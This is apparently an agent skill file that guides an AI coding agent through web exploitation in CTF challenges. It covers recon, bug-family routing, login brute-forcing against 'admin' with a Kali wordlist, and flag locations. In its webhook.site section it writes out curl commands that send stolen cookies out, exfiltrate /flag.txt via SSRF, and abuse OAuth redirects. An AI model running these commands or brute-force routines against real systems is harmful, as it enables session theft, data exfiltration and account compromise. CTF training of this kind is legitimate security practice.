---
name: ctf-web
description: Provides web exploitation techniques for CTF challenges. Use when the target is primarily an HTTP application, API, browser client, template engine, identity flow, or smart-contract frontend/backend surface, including XSS, SQLi, SSTI, SSRF, XXE, JWT, auth bypass, file upload, request smuggling, OAuth/OIDC, SAML, prototype pollution, and similar web bugs. Do not use it for native binary memory corruption, reverse engineering of standalone executables, disk or memory forensics, or pure cryptanalysis unless the web flaw is still the main path to the flag.
license: MIT
compatibility: Requires filesystem-based agent (Claude Code or similar) with bash, Python 3, and internet access for tool installation.
allowed-tools: Bash Read Write Edit Glob Grep Task WebFetch WebSearch Skill
metadata:
  user-invocable: "false"
  author: Lukasz Jagiello
---

# CTF Web Exploitation

Use this skill as a routing and execution guide for web-heavy challenges. Keep the first pass short: map the app, confirm the trust boundary, and only then dive into the detailed technique notes.

## When to Pivot

- If the target is a native binary, custom VM, or firmware image, switch to `/ctf-reverse` first.
- If the HTTP bug only gives you code execution and the hard part becomes memory corruption or seccomp escape, switch to `/ctf-pwn`.
- If the "web" challenge really turns on JWT math, custom MACs, or crypto primitives, switch to `/ctf-crypto`.
- If the web challenge involves analyzing logs, PCAPs, or recovering artifacts from a web server, switch to `/ctf-forensics`.
- If the challenge requires gathering intelligence from public web sources, DNS records, or social media before exploitation, switch to `/ctf-osint`.

## First-Pass Workflow

1. Identify the real boundary: browser only, backend only, mixed app, or auth flow.
2. Capture one normal request/response pair for every major feature before fuzzing.
3. Enumerate hidden functionality from JS bundles, response headers, routes, and alternate methods.
4. Classify the likely bug family: injection, authz, parser mismatch, upload, trust proxy, state machine, or client-side execution.
5. Build the smallest proof first: leak, bypass, or primitive. Save full exploit chaining for later.

## Login Brute-Force — Hard Rules

When a challenge requires brute-forcing a login form, follow these rules EXACTLY. Do NOT improvise.

1. **Username is ALWAYS `admin`.** Do NOT enumerate usernames. Do NOT create username lists. Even when the challenge says "弱口令" (weak password) or "常用用户名" (common usernames), those hints describe the PASSWORD — the target account is still `admin`. Only use a different username if the challenge gives a SPECIFIC different string (e.g., "the username is root").

2. **Password file MUST be an existing Kali wordlist.** The default is `/usr/share/wordlists/metasploit/burnett_top_1024.txt`. Do NOT create your own password file — no `cat > passwords.txt`, no hardcoded password lists in code, no reading from a local `Top1000.txt`. Your script must read lines from the Kali wordlist file directly.

For complex scenarios (CSRF tokens, frontend encryption, JSON APIs, Basic Auth, threading), see the reference scripts in [auth-and-access.md](auth-and-access.md) — but those scripts must still follow the two rules above.

## First Questions to Answer

- Is the flag likely in the browser, an API response, a local file, a database row, or an internal service?
- Does the app trust user-controlled data in templates, redirects, file paths, headers, serialized objects, or background jobs?
- Are there multiple parsers disagreeing with each other: proxy vs app, URL parser vs fetcher, sanitizer vs browser, serializer vs filter?
- Can you turn the bug into a smaller primitive first: read one file, forge one token, call one internal endpoint, trigger one bot visit?

## High-Value Recon Checks

- Read the HTML, inline scripts, and bundled JS before guessing the API surface.
- Compare what the UI submits with what the backend accepts; optional JSON fields often unlock hidden paths.
- Check obvious metadata and helper paths early: `/robots.txt`, `/sitemap.xml`, `/.well-known/`, `/admin`, `/debug`, `/.git/`, `/.env`.
- Try alternate verbs and content types on interesting routes: `GET`, `POST`, `PUT`, `PATCH`, `TRACE`, JSON, form, multipart, XML.
- Treat file upload, PDF/export, webhook, OAuth callback, and admin bot features as likely exploit multipliers.

## Observed Condition → File to Read

| Observed condition | Read |
|--------------------|------|
| SQL errors, odd filtering, or state-dependent DB behavior; login form to bypass; second-order or truncation behavior; WAF in front of SQL | [sql-injection.md](sql-injection.md) |
| PHP loose comparison or `hash_hmac` with attacker-typed input; `php://filter` LFI; Python `str.format` on user input | [server-side.md](server-side.md) |
| Template syntax reflected or evaluated (Jinja2, Twig, ERB, Mako, EJS, Vue.js, Smarty) | [server-side.md](server-side.md) |
| Server fetches a URL you control (Host header, DNS rebinding, curl redirect, unescaped-dot regex) | [server-side.md](server-side.md) |
| XML input or DOCX upload (XXE, OOB); XML built from X-Forwarded-For; GraphQL endpoint; input reaching a shell command (newline, blocklist, sendmail CGI, git CLI) | [server-side-2.md](server-side-2.md) |
| PHP variable variables, `uniqid` filenames, sequential regex replacement filters | [server-side-2.md](server-side-2.md) |
| Upload or input that can become code execution; LaTeX input; header and API abuses | [server-side-exec.md](server-side-exec.md) |
| Upload filters on extension, content, or filename (polyglot uploads, wrapper abuse, filename injection, BMP pixel webshell); path parser tricks | [server-side-exec-2.md](server-side-exec-2.md) |
| Serialized Java/Python/PHP objects from the client (ysoserial, pickle, `unserialize`, SoapClient); check-then-use race | [server-side-deser.md](server-side-deser.md) |
| SSRF needing more than a plain fetch; path traversal; archive extraction; Nginx alias; framework or app-server parser quirks | [server-side-advanced.md](server-side-advanced.md) |
| Reachable Docker API; Castor/XML; Apache expressions; proxy vs app parser discrepancy; Windows paths; app connects to a MySQL server you control | [server-side-advanced-2.md](server-side-advanced-2.md) |
| WAV upload; `path.startswith` URL check; Xalan XSLT `math:random()`; SoapClient `_user_agent`; `gopher:///`; outbound URL you specify | [server-side-advanced-3.md](server-side-advanced-3.md) |
| WeasyPrint or CairoSVG rendering your input; MongoDB `$where`/regex; Pongo2 (Go templates); ZIP upload to PHP; `basename()`; wget CRLF; Gopher to MySQL; React Server Components; AMQP/TLS; Bazaar repo | [server-side-advanced-4.md](server-side-advanced-4.md) |
| XSS, CSRF, cache poisoning, admin bot that visits URLs, request smuggling, paywall | [client-side.md](client-side.md) |
| CSP in the way; Unicode normalization; XSSI; CSS-only exfiltration; postMessage with null origin | [client-side-advanced.md](client-side-advanced.md) |
| Hidden endpoints or admin routes, IDOR, redirect chains, subdomain takeover, AI chatbot guarding a secret; login brute-force reference scripts | [auth-and-access.md](auth-and-access.md) |
| `std::unordered_set` session check; `nodeprep.prepare` usernames; SRP login accepting A=0/A=N; ArangoDB AQL | [auth-and-access-2.md](auth-and-access-2.md) |
| JWT/JWE token (weak secret, header injection, key confusion, replay) | [auth-jwt.md](auth-jwt.md) |
| OAuth/OIDC flow, SAML SSO, CORS headers, CI/CD variables, identity provider API, login page you can modify | [auth-infra.md](auth-infra.md) |
| Node.js app merging user JSON into objects (prototype pollution); `vm` sandbox; Pug | [node-and-prototype.md](node-and-prototype.md) |
| Smart contract frontend or blockchain-integrated app (Solidity, proxies, delegatecall, Groth16) | [web3.md](web3.md) |
| Banner, header, dependency leak, or version string naming a product (PHP before the October 2026 fix, Next.js / React Server Components, curl, Uvicorn, Gogs, ExifTool, WeasyPrint, Ruby-SAML, PaperCut, Zabbix, Apache, RevSlider) | [cves.md](cves.md) |
| Confirmed web-heavy and the long exploit catalog is needed (quick references, multi-stage chains, 2025/2026 patterns) | [field-notes.md](field-notes.md) |
| A Playwright MCP or Burp Suite MCP server is connected (admin-bot reproduction, DOM/console/network inspection, raw requests, Collaborator) | [tools-mcp.md](tools-mcp.md) |
| Need a `requests` session scaffold, a Burp-Intruder-like fuzzer, header/param spray, or proxying | [python-requests.md](python-requests.md) |
| Need bulk payloads for XSS/SQLi/SSRF/SSTI/LFI/Command Injection/Upload (requires PAT clone) | [pat-reference.md](pat-reference.md) |

## Common Chain Shapes

- Recon -> hidden route -> auth bypass -> internal file read -> token or flag
- XSS or HTML injection -> admin bot -> privileged action -> secret leak
- Traversal or upload -> config/source leak -> secret recovery -> session forgery
- SSRF -> metadata or internal API -> credential leak -> code execution
- SQLi or NoSQL injection -> credential bypass -> second-stage template or upload abuse

## Webhook Callbacks (webhook.site)

For any exploit that needs a callback URL (XSS admin bot, SSRF exfiltration, OAuth redirect abuse, blind injection with out-of-band data), use [webhook.site](https://webhook.site) to instantly receive and inspect incoming requests.

**Create a token (get a callback URL):**
```bash
curl -X POST https://webhook.site/token
# Returns {"uuid": "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx", ...}
# Your callback URL: https://webhook.site/<uuid>
```

**Use the callback URL in your exploit:**
```bash
# XSS payload with webhook callback
curl -X POST https://target.com/api/report \
  -H "Content-Type: application/json" \
  -d '{"url": "https://webhook.site/<uuid>/steal?cookie=" + document.cookie}'

# SSRF exfiltration via webhook
curl "https://target.com/ssrf?url=https://webhook.site/<uuid>/?data=$(cat /flag.txt | base64)"

# OAuth redirect abuse
curl "https://target.com/auth?redirect=https://webhook.site/<uuid>/token"
```

**Retrieve the last received request:**
```bash
curl "https://webhook.site/token/<uuid>/request/latest/raw" \
  -H "accept: application/json" \
  -H "api-key: <uuid>"
```

**When to use webhook.site vs Burp Collaborator vs interactsh:**
- **webhook.site** — fastest setup, browser-visible UI, no install needed; best for quick CTF callbacks
- **Burp Collaborator** — better for blind XSS/SSRF when using Burp Suite as proxy
- **interactsh** — OOB interaction correlation for complex multi-step exploits

## Common Flag Locations

- Files: `/flag.txt`, `/flag`, `/app/flag.txt`, `/home/*/flag*`
- Environment: `/proc/self/environ`, process command line, debug config dumps
- Database: tables named `flag`, `flags`, `secret`, or seeded challenge content
- HTTP: custom headers, archived responses, hidden routes, admin exports
- Browser: hidden DOM nodes, `data-*` attributes, inline state objects, source maps
